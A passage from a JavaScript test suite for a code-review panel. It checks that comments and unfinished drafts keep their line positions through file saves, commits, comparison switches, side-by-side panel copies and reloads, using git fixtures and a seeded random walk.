    put({ "src/arms.ts": arms("// One.\n// Two.\n// Three.\n") });
    await pick(it, "src/arms.ts");
    assert.deepEqual([saidOn(it), cardsOn(it)], [[["18", undefined]], [18]]);
  } finally {
    await git("checkout", "-q", "--", ".");
    await git("switch", "-q", "main");
  }
});

test("words half typed are on their own line after another session was looked at, though the file was saved meanwhile", async () => {
  await git("switch", "-q", "-C", "away", shas.arms);
  try {
    const it = await open({ isUp: false });
    await compared(it, "branch");
    typeOn(it, 15, "half a thought");
    host.state.terminals.push({ ...host.state.terminals[0], address: "t2", cwd: home });
    it.panel.pin("t2", it.cx);
    it.draw();
    await it.settle();
    put({ "src/arms.ts": arms("// One.\n// Two.\n// Three.\n") });
    it.panel.pin("t1", it.cx);
    it.draw();
    await it.settle();
    await pick(it, "src/arms.ts");
    assert.deepEqual([it.panel.draft, lineOn(it)], ["half a thought", [18]]);
  } finally {
    await git("checkout", "-q", "--", ".");
    await git("switch", "-q", "main");
  }
});

// Two copies side by side on one file, and what each does by itself. The file's saved with lines more on top, `lines` in all.
const beside = async (job) => {
  await git("switch", "-q", "-C", "beside", shas.arms);
  try {
    const it = await open({ isUp: false });
    await compared(it, "branch");
    const other = { ...it, panel: await it.second({ ...it.panel.options, compare: "branch" }) };
    other.draw = () => other.panel.render(it.cx);
    await pick(other, "src/arms.ts");
    const quiet = async ({ panel }) => {
      while (panel.loading || panel.isSeeking) await new Promise((done) => setTimeout(done, 2));
      await it.settle();
    };
    await quiet(other);
    await job({
      it,
      other,
      save: (lines) => put({ "src/arms.ts": arms("// More.\n".repeat(lines)) }),
      looks: async (one) => {
        one.panel.refresh(it.cx, true);
        await quiet(one);
        one.draw();
        await quiet(one);
      },
      draws: async (one) => {
        one.panel.followDraft();
        one.draw();
        await quiet(one);
      },
    });
  } finally {
    await git("checkout", "-q", "--", ".");
    await git("switch", "-q", "main");
  }
};

test("a comment stays on its line while another copy still shows the file from before a save", () =>
  beside(async ({ it, other, save, looks, draws }) => {
    save(3);
    await looks(it);
    typeOn(it, 18, "why null?");
    it.panel.addComment(it.cx);
    await draws(other);
    assert.deepEqual([cardsOn(it), cardsOn(other)], [[18], [15]], "each has it on its line, as each shows the file");
    assert.equal(it.panel.pending()[0].lines, "18");
    await looks(other);
    await draws(it);
    assert.deepEqual([it.panel.pending()[0].lines, cardsOn(it), cardsOn(other)], ["18", [18], [18]]);
  }));

test("a comment made on the file from before a save is on its line in a copy that has the save", () =>
  beside(async ({ it, other, save, looks, draws }) => {
    save(3);
    await looks(other);
    typeOn(it, 15, "why null?");
    it.panel.addComment(it.cx);
    await draws(other);
    assert.deepEqual([cardsOn(it), cardsOn(other)], [[15], [18]]);
    await looks(it);
    save(5);
    await looks(other);
    await looks(it);
    assert.deepEqual([it.panel.pending()[0].lines, cardsOn(it), cardsOn(other)], ["20", [20], [20]]);
  }));

test("a copy that opens the file only after a save moves a comment by its line, not by its words", () =>
  beside(async ({ it, other, save, looks }) => {
    typeOn(it, 15, "why null?");
    it.panel.addComment(it.cx);
    await pick(it, "a.txt");
    await pick(other, "a.txt");
    save(2);
    await pick(other, "src/arms.ts");
    assert.equal(it.panel.pending()[0].lines, "17");
    await pick(it, "src/arms.ts");
    await looks(it);
    assert.deepEqual([it.panel.pending()[0].lines, cardsOn(it)], ["17", [17]]);
  }));

test("a comment on a commit's line has its card on that line in a copy that still shows the file from before a save", () =>
  beside(async ({ it, other, save, looks, draws }) => {
    await compared(it, "unpushed");
    save(3);
    typeOn(it, 15, "why null?");
    it.panel.addComment(it.cx);
    await draws(other);
    assert.deepEqual(cardsOn(other), [15]);
    await looks(other);
    assert.deepEqual([cardsOn(it), cardsOn(other), it.panel.pending()[0].lines], [[15], [18], "15"]);
  }));

test("a comment on a new line has its card in a copy where that line isn't new", () =>
  beside(async ({ it, other, looks, draws }) => {
    put({ "src/arms.ts": arms().replace("kind === 1", "kind === 11") });
    other.panel.setOption("compare", "uncommitted", it.cx);
    await looks(other);
    await pick(other, "src/arms.ts");
    await looks(it);
    typeOn(it, 6, "why null?");
    it.panel.addComment(it.cx);
    await draws(other);
    assert.deepEqual([cardsOn(it), cardsOn(other)], [[6], [6]]);
  }));

test("a box stays on its line while another copy shows the file from before a save, or after one", () =>
  beside(async ({ it, other, save, looks, draws }) => {
    save(3);
    await looks(it);
    typeOn(it, 18, "half a thought");
    it.panel.keepDraft();
    other.panel.restoreTyped();
    for (let i = 0; i < 3; i++) for (const one of [other, it]) await draws(one);
    assert.deepEqual([lineOn(it), lineOn(other)], [[18], [15]]);
    await looks(other);
    for (let i = 0; i < 3; i++) for (const one of [other, it]) await draws(one);
    assert.deepEqual([lineOn(it), lineOn(other)], [[18], [18]]);
    save(6);
    for (const one of [other, it, other, it]) await looks(one);
    assert.deepEqual([lineOn(it), lineOn(other), it.panel.draft], [[21], [21], "half a thought"]);
  }));

test("a comment whose line was then taken out says which file its number is from", async () => {
  await git("switch", "-q", "-C", "rewritten", shas.arms);
  try {
    const it = await open({ isUp: false });
    put({ "src/arms.ts": arms("// One.\n") });
    await compared(it, "branch");
    typeOn(it, 16, "why null?");
    it.panel.addComment(it.cx);
    await compared(it, "uncommitted");
    put({ "src/arms.ts": arms("// One.\n").split("\n").toSpliced(15, 1).join("\n") });
    it.panel.refresh(it.cx, true);
    await it.settle();
    const [c] = it.panel.pending(),
      { marks, from } = c;
    assert.deepEqual([marks, from], [["-15"], `${shas.arms}:src/arms.ts`]);
    await compared(it, "unpushed");
    assert.deepEqual(it.panel.pending(), [c]);
  } finally {
    await git("checkout", "-q", "--", ".");
    await git("switch", "-q", "main");
  }
});

test("a save while a comment's place in a commit is looked up gives it no other line's number", async () => {
  await git("switch", "-q", "-C", "between", shas.arms);
  try {
    const it = await open({ isUp: false }),
      { exec } = host.state,
      more = "// One.\n// Two.\n// Three.\n";
    await compared(it, "branch");
    typeOn(it, 15, "why null?");
    it.panel.addComment(it.cx);
    let asked = 0;
    host.state.exec = async (cmd, args, options) => {
      const isLookup = args.includes("--patience"),
        said = await exec(cmd, args, options);
      if (isLookup && asked++ === 0) put({ "src/arms.ts": arms(more) });
      return said;
    };
    await compared(it, "unpushed");
    assert.ok(asked, "the save fell in between");
    await compared(it, "branch");
    assert.deepEqual([saidOn(it), cardsOn(it)], [[["18", undefined]], [18]]);
  } finally {
    await git("checkout", "-q", "--", ".");
    await git("switch", "-q", "main");
  }
});

test("a file whose lines all changed places can't hold up the panel", async () => {
  const { moverIn } = await import("./line-now.js"),
    lines = Array.from({ length: 10_000 }, (_, i) => [`p${i + 2}`, `p${i + 1}`]).flat(),
    from = performance.now(),
    move = moverIn(lines.join("\n"), `x\n${lines.join("\n")}`);
  assert.ok(performance.now() - from < 1000);
  for (let n = 1; n <= lines.length; n++) assert.ok([null, n + 1].includes(move(n)), `line ${n} is unknown at worst`);
});

// Random runs of all that can move a line or take words away, over a file whose lines nearly all read alike. In it `if (kind === 7) {`
// stands once, so the line after that is always known, in the files and in every commit. One that fails says its seed:
// SEED=7 RUNS=1 node --test focus-view.test.mjs
const armsOf = (kinds, top) =>
  `${top}export function go(kind) {\n${kinds.map(({ kind, isShort }) => `  if (kind === ${kind}) {\n${isShort ? "" : "    return null;\n"}  }\n`).join("")}}\n`;
const lineOf = (words, kind) => {
  const lines = words.split("\n"),
    at = lines.indexOf(`  if (kind === ${kind}) {`);
  return at >= 0 && lines[at + 1] === "    return null;" ? at + 2 : null;
};
// The arm line n is in, or NaN for a line that isn't one's own.
const kindAt = (words, n) => Number(/^ {2}if \(kind === (\d+)\)/.exec(words.split("\n")[n - 2])?.[1]);
// The words of the file those lines are known to be counted in.
const TEXTS = Symbol.for("tc-changes.texts"),
  textIn = (on) => globalThis[TEXTS]?.get(on?.textId);
async function walk(seed) {
  const { linesNow } = await import("./line-now.js");
  let turn = seed * 7919 + 1;
  const random = (n) => {
    turn = (Math.imul(turn, 48271) >>> 0) % 2147483647 || 1;
    return turn % n;
  };
  const PATH = "src/arms.ts",
    said = [],
    commits = new Map();
  let next = 100,
    top = "",
    kinds = Array.from({ length: 8 }, (_, kind) => ({ kind, isShort: false }));
  const save = () => put({ [PATH]: armsOf(kinds, top) }),
    words = () => readFileSync(join(root, PATH), "utf8"),
    commit = async () => {
      await git("add", "-A");
      await git("commit", "-q", "--allow-empty", "-m", "more");
      commits.set(await git("rev-parse", "HEAD"), words());
    };
  await git("switch", "-q", "-C", "walk", shas.base);
  put({ "a.txt": "hello\n" });
  await git("add", "-A");
  if (random(2)) await git("update-ref", "refs/remotes/origin/walk", "HEAD");
  save();
  await commit();
  if (!random(3)) await git("update-ref", "refs/remotes/origin/walk", "HEAD");
  await git("config", "branch.walk.remote", "origin");
  await git("config", "branch.walk.merge", "refs/heads/walk");
  let it = await open({ isUp: false }),
    typing = null, // The kind whose line the words are about.
    isAway = false;
  const seen = new Map(), // The files each comment, and the words half typed, were last counted in, as only a look at them says.
    unsure = new Set(); // Those whose file changed while the panel was gone, which are found by their words alone.
  const refresh = async () => {
    it.panel.refresh(it.cx, true);
    await it.settle();
    it.draw();
  };
  let other = null; // Another copy of the panel, on a comparison of its own.
  // The line each card is under, by its comment, and the box's.
  const placesIn = ({ panel }) =>
    [...panel.layoutInline().cards].flatMap(([i, cards]) =>
      cards.map(({ c }) => `${c?.id ?? "box"} ${panel.rows[i].kind}${panel.rows[i].number}`),
    );
  const about = ({ text }) => Number(/\d+/.exec(text)[0]),
    // An arm taken out where another got its line reads as that other one renamed, so its line is that one's from there on.
    later = new Map(),
    from = new Map(), // The file each was last seen on its line in.
    isOn = (text, n, id, kind) => {
      const its = [kind, ...(later.get(id) ?? [])],
        there = its.map((one) => lineOf(text, one)).filter(Boolean);
      if (there.length) return from.set(id, text) && there.includes(n);
      const now = kindAt(text, n);
      if (!now || (lineOf(from.get(id) ?? "", now) && lineOf(words(), now))) return false;
      from.set(id, text);
      later.set(id, [...its.slice(1), now]);
      return true;
    },
    shown = () => (it.panel.viewedTo ? commits.get(it.panel.viewedTo) : (it.panel.viewedText ?? null)),
    isListed = () => it.panel.open === PATH && it.panel.view() === "list";
  const edit = () => {
    const at = random(kinds.length),
      how = random(4);
    if (how === 0) {
      kinds = kinds.toSpliced(at, 0, { kind: next++, isShort: false });
    } else if (how === 1 && kinds.length > 4) kinds = kinds.toSpliced(at, 1);
    else if (how === 2) {
      kinds = kinds.with(at, { ...kinds[at], isShort: !kinds[at].isShort });
    } else top = random(2) ? `${top}// Line ${next++}.\n` : "";
    save();
  };
  const choose = (isOld = false) => {
    const { panel } = it,
      rows = [...panel.rows.keys()].filter(
        (i) =>
          (isOld ? "-" : "+ ").includes(panel.rows[i].kind) &&
          /return null/.test(panel.rows[i].text) &&
          (!isOld || /[- ]/.test(panel.rows[i - 1]?.kind)) &&
          /kind === \d/.test(panel.rows[i - 1]?.text ?? ""),
      );
    if (typing !== null || panel.draft || !isListed() || !rows.length) return null;
    const row = rows[random(rows.length)];
    panel.sel = { path: PATH, a: row, b: row };
    return Number(/kind === (\d+)/.exec(panel.rows[row - 1].text)[1]);
  };
  const say = (text) => {
    it.panel.comment.listeners.focus?.({}, it.cx);
    it.panel.comment.set_value(text);
    it.panel.comment.listeners.change({}, it.cx);
  };
  // What can happen, each with how often. One that can't just now says false.
  const OPS = {
    edit: [4, async () => (edit(), refresh())],
    unseen: [1, async () => edit()], // Saved, and the panel hasn't looked yet.
    commit: [2, async () => (await commit(), refresh())],
    push: [1, async () => (await git("update-ref", "refs/remotes/origin/walk", "HEAD"), refresh())],
    compare: [
      4,
      async () => {
        const others = ["branch", "unpushed", "uncommitted"].filter((name) => name !== it.panel.options.compare);
        it.panel.setOption("compare", others[random(2)], it.cx);
        await it.settle();
        if (random(4) && it.panel.files.some(({ path }) => path === PATH)) await pick(it, PATH);
      },
    ],
    beside: [
      1,
      async () => it.panel.open !== "a.txt" && it.panel.files.some(({ path }) => path === "a.txt") && pick(it, "a.txt"),
    ],
    file: [3, async () => !isListed() && it.panel.files.some(({ path }) => path === PATH) && pick(it, PATH)],
    comment: [
      3,
      async () => {
        const kind = choose();
        if (kind === null) return false;
        say(`done ${kind}.`);
        it.panel.addComment(it.cx);
      },
    ],
    type: [
      3,
      async () => {
        const kind = choose();
        if (kind === null) return false;
        say(`half ${kind}.`);
        typing = kind;
        from.set("draft", shown());
        if (random(2)) it.panel.keepDraft();
      },
    ],
    more: [1, async () => typing !== null && it.panel.sel && it.panel.draft && say(`half ${typing}. and more`)],
    gone: [
      2,
      async () => {
        const kind = choose(true);
        if (kind === null) return false;
        say(`gone ${kind}.`);
        it.panel.addComment(it.cx);
      },
    ],
    other: [
      3,
      async () => {
        const isOpen = isListed() && !isAway,
          compare = ["branch", "unpushed", "uncommitted"][random(3)];
        it.panel.keepDraft();
        it.panel.followDraft();
        it.draw(); // It may still be looking for a line itself.
        while (it.panel.isSeeking) await new Promise((done) => setTimeout(done, 2));
        const were = isOpen && placesIn(it);
        if (!other) {
          const panel = await it.second({ ...it.panel.options, compare });
          other = { ...it, panel, draw: () => panel.render(it.cx) };
        } else other.panel.setOption("compare", compare, it.cx);
        const still = async () => {
          for (let i = 0; i < 3; i++) {
            while (other.panel.loading || other.panel.isSeeking) await new Promise((done) => setTimeout(done, 2));
            await it.settle();
            for (const { panel, draw } of [other, it]) {
              panel.followDraft();
              draw();
            }
          }
        };
        await still();
        if (!other.panel.files.some(({ path }) => path === PATH)) return;
        await pick(other, PATH);
        await still();
        if (typing !== null && !isAway && other.panel.draft && random(2)) {
          other.panel.comment.listeners.focus?.({}, it.cx);
          other.panel.comment.set_value(`${other.panel.draft} on`);
          other.panel.comment.listeners.change({}, it.cx);
          other.panel.typedAt = 1;
          other.panel.followDraft();
          await still();
        }
        if (!isOpen) return;
        // Words that waited for their line can find it through the other copy.
        const now = placesIn(it).filter((at) => !at.startsWith("box") || were.some((was) => was.startsWith("box")));
        assert.deepEqual(now, were, `another copy moved something, seed ${seed}: ${said.join(" ")}`);
      },
    ],
    // The other copy draws, still showing the file from before the last saves, and may look again after that.
    late: [
      3,
      async () => {
        if (!other || other.panel.open !== PATH || isAway) return false;
        const were = isListed() && placesIn(it);
        for (let i = 0; i < 3; i++) {
          if (i === 1 && random(2)) other.panel.refresh(it.cx, true);
          for (const { panel, draw } of [other, it]) {
            panel.followDraft();
            draw();
            while (panel.loading || panel.isSeeking) await new Promise((done) => setTimeout(done, 2));
          }
          await it.settle();
        }
        const text = other.panel.viewedTo ? commits.get(other.panel.viewedTo) : other.panel.viewedText;
        for (const [index, cards] of other.panel.layoutInline().cards)
          for (const { c } of cards) {
            if (!c || c.from !== undefined || unsure.has(c.id) || later.get(c.id)?.length) continue;
            const line = lineOf(text ?? "", about(c));
            if (line !== null)
              assert.equal(
                other.panel.rows[index].number,
                line,
                `${c.text} is under another line in a copy that's behind, seed ${seed}: ${said.join(" ")}`,
              );
          }
        if (!were) return;
        const now = placesIn(it).filter((at) => !at.startsWith("box") || were.some((was) => was.startsWith("box")));
        assert.deepEqual(now, were, `a copy that's behind moved something, seed ${seed}: ${said.join(" ")}`);
      },
    ],
    finish: [
      1,
      async () => {
        const { panel } = it;
        if (typing === null || !panel.sel || !panel.draft) return false;
        // Rewritten in the files, its box keeps its place, and it's about what stands there now.
        if (!panel.sel.whole?.on && lineOf(shown() ?? "", typing) === null) return false;
        panel.addComment(it.cx);
        const { id } = panel.pending().at(-1);
        if (unsure.has("draft")) unsure.add(id);
        later.set(id, later.get("draft") ?? []);
        from.set(id, from.get("draft"));
        later.delete("draft");
        typing = null;
        unsure.delete("draft");
        seen.delete("draft");
      },
    ],
    tick: [1, async () => it.panel.followDraft()],
    away: [
      1,
      async () => {
        await go(it, isAway ? null : { compare: "pull", pull: ABOVE });
        isAway = !isAway;
      },
    ],
    reload: [
      1,
      async () => {
        globalThis[TEXTS]?.clear(); // As when Herdr was closed.
        if (it.panel.typedAt) it.panel.typedAt = 1; // Half a second went by.
        it.panel.followDraft();
        other = null;
        it = await open({ isUp: false, keep: true });
        for (let i = 0; i < 4; i++) {
          it.draw();
          it.over();
          await it.settle();
        }
        if (it.panel.draft) it.panel.comment.listeners.focus({}, it.cx); // As its box says once it has the keyboard again.
      },
    ],
  };
  const names = Object.entries(OPS).flatMap(([name, [often]]) => Array(often).fill(name));
  try {
    for (let step = 0; step < 30; step++) {
      const op = step < 2 ? ["compare", "file"][step] : names[random(names.length)],
        known = new Map(it.panel.pending().map((c) => [c.id, textIn(c)])),
        hadBox = Boolean(it.panel.sel);
      if ((await OPS[op][1]()) === false) continue;
      said.push(op);
      if (op === "reload") known.clear();
      it.draw();
      const { panel } = it,
        where = `seed ${seed}: ${said.join(" ")}`,
        now = shown();
      if (typing !== null)
        assert.ok(
          (panel.draft + JSON.stringify(host.state.shared)).includes(`half ${typing}.`),
          `the words are gone, ${where}`,
        );
      if (isAway) continue;
      const sent = await linesNow(panel.pending(), panel.gitIn());
      for (const [i, c] of panel.pending().entries()) {
        const text = textIn(c);
        if (c.from !== undefined) {
          const old = commits.get(c.from.split(":")[0]);
          assert.equal(Number.parseInt(c.lines), lineOf(old, about(c)), `${c.text} names another old line, ${where}`);
          continue;
        }
        if (c.at) seen.delete(c.id);
        else if (text) {
          if (!known.get(c.id) && seen.has(c.id) && seen.get(c.id) !== text) unsure.add(c.id);
          seen.set(c.id, text);
          // With its own line rewritten it's on the nearest one that reads the same, or on none.
        } else if (!seen.has(c.id) || lineOf(words(), about(c)) === null) unsure.add(c.id);
        if (unsure.has(c.id)) continue;
        const counted = c.at ? commits.get(c.at) : text;
        if (counted && !isOn(counted, Number(c.lines), c.id, about(c))) {
          const isGone = [about(c), ...(later.get(c.id) ?? [])].every((one) => lineOf(counted, one) === null);
          assert.ok(isGone && !c.at, `${c.text} names another line, ${where}`);
          unsure.add(c.id); // Its own line isn't in the file any more, so it's on the nearest one that reads the same.
          continue;
        }
        if (c.at && /^\d+$/.test(sent[i].lines)) {
          const its = `${c.id} sent`;
          from.set(its, counted);
          later.set(its, later.get(c.id) ?? []);
          assert.ok(
            isOn(words(), Number(sent[i].lines), its, about(c)),
            `${c.text} is sent with another line, ${where}`,
          );
        }
      }
      if (!isListed() || !now || op === "unseen") continue;
      if (panel.sel && typing !== null) {
        const on = panel.wordsOn,
          text = on && !on.at ? textIn(on) : null;
        if (op === "reload" && on && !on.at && seen.get("draft") !== now) unsure.add("draft");
        if (text) seen.set("draft", text);
        else if (on && !on.at && (!hadBox || op === "reload") && seen.get("draft") !== now) unsure.add("draft");
      }
      for (const [index, cards] of panel.layoutInline().cards)
        for (const { c, box } of cards) {
          const kind = c ? about(c) : typing;
          if (kind === null || unsure.has(c?.id ?? "draft")) continue;
          if (box && panel.sel?.whole?.isNear) continue; // Its words name the commit that line is in.
          if (c?.from !== undefined) {
            const old = commits.get(panel.diffBase.split(":")[0]);
            assert.equal(panel.rows[index].number, lineOf(old, kind), `gone ${kind} is under another line, ${where}`);
            continue;
          }
          if (lineOf(now, kind) === null && !panel.viewedTo) {
            // Rewritten in the files, where it keeps its place. Words half typed are about what stands there from then on.
            const there = box && kindAt(now, panel.rows[index].number);
            if (there) {
              if (lineOf(now, there) === null) unsure.add("draft"); // On what's left of its own, which this has no name for.
              later.set("draft", [there]);
              from.set("draft", now);
            } else if (box) unsure.add("draft"); // On a line of no arm, like the last "}".
            continue;
          }
          assert.ok(
            isOn(now, panel.rows[index].number, c?.id ?? "draft", kind),
            `${kind} is shown under another line, ${where}`,
          );
        }
    }
  } finally {
    delete globalThis[Symbol.for("tc.typing")]?.["tc-changes"];
    await git("update-ref", "-d", "refs/remotes/origin/walk");
    await git("checkout", "-q", "--", ".");
    await git("switch", "-q", "main");
  }
}
test("random saves, commits, comparisons and reloads lose no words, and no comment names a line it isn't about", async () => {
  const first = Number(process.env.SEED ?? 1),
    runs = Number(process.env.RUNS ?? 12);
  for (let seed = first; seed < first + runs; seed++) await walk(seed);
});

test("words whose keeping failed once are still there after another pull request", async () => {
  for (const isAtRest of [true, false]) {
    const it = await open();
    await type(it, "half a thought");
    const { shared } = host.state;
    let fails = 1;
    host.state.shared = new Proxy(shared, {
      set(all, key, value) {
        if (String(key).endsWith("#drafts") && fails-- > 0) throw new Error("full");
        all[key] = value;
        return true;
      },
    });
    if (isAtRest) it.panel.keepDraft();
    await go(it, { pull: ABOVE });
    await go(it, { pull: URL_OF });
    await listed(it);
    assert.equal(it.panel.draft, "half a thought", `${isAtRest}`);
  }
});

test("a pull request written with other capitals is the same one", async () => {
  const it = await open();
  await type(it, "half a thought");
  await go(it, { pull: URL_OF.replace("ada", "Ada").replace("https", "http") });
  await listed(it);
  assert.equal(it.panel.draft, "half a thought");
});

test("an edit is saved and the comment set aside for it waits", async () => {
  for (const words of ["first, and more", ""]) {
    const it = await open(),
      { panel, cx } = it;
    await type(it, "first");
    panel.addComment(cx);
    const on = await type(it, "a new one", 1);
    panel.keepDraft();
    panel.editComment(panel.pending()[0].id, cx);
    panel.setDraft(words);
    panel.typedAt = Date.now();
    await go(it, { pull: ABOVE });
    await go(it, { pull: URL_OF });
    await listed(it);
    assert.equal(panel.pending()[0].text, words || "first"); // As in another folder, an edit is saved, unless it's empty.
    assert.equal(panel.draft, "a new one");
    assert.deepEqual(panel.draftLines(panel.sel), on);
  }
});

test("a comment stays on its own lines while another change shows the same words further down", async () => {
  const it = await open(),
    { panel, cx } = it;
  await type(it, "why the newest?");
  panel.addComment(cx);
  const was = panel.pending();
  assert.equal(was[0].at, shas.head);
  for (const other of [{ pull: ABOVE }, { compare: "branch", pull: null }]) {
    await go(it, other);
    await listed(it);
    assert.deepEqual(panel.pending(), was);
  }
});

test("the same one pressed again puts words set aside before Escape is pressed", async () => {
  for (const over of [{}, { path: "src/net/socket.ts" }])
    for (const isWhole of [false, true]) {
      const it = await open(),
        { panel, cx } = it;
      if (isWhole) panel.wholeFile("src/chat/merge.ts", 3, cx);
      await it.settle();
      await type(it, "half a thought");
      panel.keepDraft();
      await go(it, over);
      assert.equal(panel.view(), "reader");
      escape(it);
      assert.equal(panel.drafts()[0]?.words, "half a thought");
      if (host.state.shared["tc-changes.shown"]) escape(it);
      assert.ok(!host.state.shared["tc-changes.shown"]);
    }
});

test("what was typed since in another copy isn't written over", async () => {
  const it = await open(),
    { panel } = it;
  await type(it, "why the newest?");
  panel.keepDraft();
  const key = Object.keys(host.state.shared).find((name) => name.endsWith("#drafts")),
    [kept] = host.state.shared[key];
  host.state.shared[key] = [{ ...kept, words: "why the newest? and more" }];
  await go(it, { pull: ABOVE });
  assert.equal(host.state.shared[key][0].words, "why the newest? and more");
  await go(it, { pull: URL_OF });
  assert.equal(panel.draft, "why the newest? and more");
});

test("Escape in Reader never drops words whose box isn't there", async () => {
  const it = await open(),
    { panel, cx } = it;
  panel.wholeFile("src/chat/merge.ts", 3, cx);
  await it.settle();
  await type(it, "half a thought");
  panel.keepDraft();
  panel.showView("reader", cx);
  await it.settle();
  escape(it);
  assert.equal(panel.draft, "half a thought");
  assert.equal(panel.drafts().length, 1);
});

test("one that was opened in a tab shows there, and goes when a session is picked", async () => {
  const it = await open({ from: { compare: "pull", pull: URL_OF } });
  assert.match(text(it.draw()), /Merged chats/);
  it.panel.pin(null, it.cx);
  assert.equal(it.panel.options.compare, "branch");
  assert.doesNotMatch(text(it.draw()), /Merged chats|merge\.ts/);
});

test("a slow one holds up nothing that's gone to instead", async () => {
  const it = await open({ isUp: false }),
    { panel, cx } = it;
  writeFileSync(join(root, "loose.txt"), "x\n");
  try {
    panel.setOption("compare", "uncommitted", cx);
    await it.settle();
    panel.showView("list", cx);
    await it.settle();
    let answer;
    held = new Promise((done) => {
      answer = done;
    });
    press({ pull: ABOVE });
    it.draw();
    await new Promise((done) => setTimeout(done, 60));
    delete host.state.shared["tc-changes.shown"];
    assert.doesNotMatch(text(it.draw()), /No uncommitted changes/);
    for (let i = 0; i < 100 && !panel.files.length; i++) await new Promise((done) => setTimeout(done, 20));
    assert.deepEqual([panel.files.map(({ path }) => path), panel.loading], [["loose.txt"], false]);
    answer();
    await it.settle();
    assert.equal(panel.files.length, 1);
  } finally {
    held = null;
    rmSync(join(root, "loose.txt"));
  }
});

test("a session keeps the view it was left in, whatever a whole file was looked at from", async () => {
  const mine = { compare: "pull", pull: URL_OF, target: "t1" };
  const it = await open({ isUp: false }),
    { panel, cx } = it;
  panel.wholeFile("src/chat/merge.ts", 3, cx);
  await it.settle();
  await go(it, mine);
  await go(it, null);
  assert.equal(panel.view(), "reader");
  panel.showView("list", cx);
  await it.settle();
  await go(it, mine);
  assert.equal(panel.view(), "reader");
  panel.wholeFile("src/chat/merge.ts", 3, cx);
  await it.settle();
  await go(it, null);
  assert.equal(panel.view(), "list");
});

test("a whole file looked at from Reader ends once you're at another session, whose first press on Reader opens it", async () => {
  const other = tempFolder("focus-view-other-").replaceAll("\\", "/");
  await run(other, ["init", "-q", "-b", "main"]);
  writeFileSync(join(other, "a.txt"), "one\n");
  for (const cwd of [other, root]) {
    const it = await open({ isUp: false }),
      { panel, cx } = it,
      at = async (terminal, cwd) => {
        host.state.focused = { terminal, cwd };
        it.draw();
        await it.settle();
      };
    host.state.terminals = [...host.state.terminals, { ...host.state.terminals[0], address: "t2", cwd, name: "b" }];
    await at("t2", cwd);
    panel.showView("list", cx);
    await it.settle();
    await at("t1", root);
    panel.wholeFile("src/chat/merge.ts", 3, cx);
    await it.settle();
    assert.deepEqual([panel.view(), panel.options.wholeFile], ["list", true]);
    await at("t2", cwd);
    assert.deepEqual([panel.view(), panel.options.wholeFile], ["list", false], "in List as it was left");
    panel.showView("reader", cx);
    assert.equal(panel.view(), "reader");
    await it.settle();
    await at("t1", root);
    assert.equal(panel.view(), "reader", "where the look at the whole file began");
  }
});

test("Escape still closes it once the session a whole file was looked at from has ended", async () => {
  const it = await open({ isUp: false });
  await go(it, { compare: "branch", pull: null, target: "t1" });
  it.panel.wholeFile("src/chat/merge.ts", 3, it.cx);
  await it.settle();
  host.state.terminals = [];
  for (let i = 0; i < 2; i++) {
    escape(it);
    await it.settle();
  }
  assert.ok(!host.state.shared["tc-changes.shown"]);
});

test("the last of several quick presses is what shows", async () => {
  for (const ms of [0, 5, 20]) {
    const it = await open(),
      pause = () => new Promise((done) => setTimeout(done, ms));
    for (const next of [{ pull: ABOVE }, { compare: "uncommitted", pull: null }, { compare: "pull", pull: ABOVE }]) {
      press(next);
      it.draw();
      await pause();
    }
    await it.settle();
    assert.match(text(it.draw()), /The one above/);
    assert.doesNotMatch(text(it.draw()), /Merged chats/);
  }
});

test("a line can't hold up the panel, however its quotes are written", async () => {
  const { namesOn } = await import("./deeper.js"),
    from = performance.now();
  namesOn(`'${"\\".repeat(60)}`);
  namesOn(`'${"\\a".repeat(20_000)}`);
  namesOn("'".repeat(50_000) + "a".repeat(50_000));
  assert.ok(performance.now() - from < 200);
  assert.deepEqual(namesOn(`const kept = mergeChats("older \\"one\\"", newer) // byNewest`), [
    "mergeChats",
    "newer",
    "kept",
  ]);
});

test("every row has an id of its own", async () => {
  const it = await open();
  it.panel.reader.toggle("rest", it.cx);
  const ids = findAll(it.draw(), (node) => node.elementId).map((node) => node.elementId);
  assert.deepEqual(
    ids.filter((id, i) => ids.indexOf(id) !== i),
    [],
  );
});
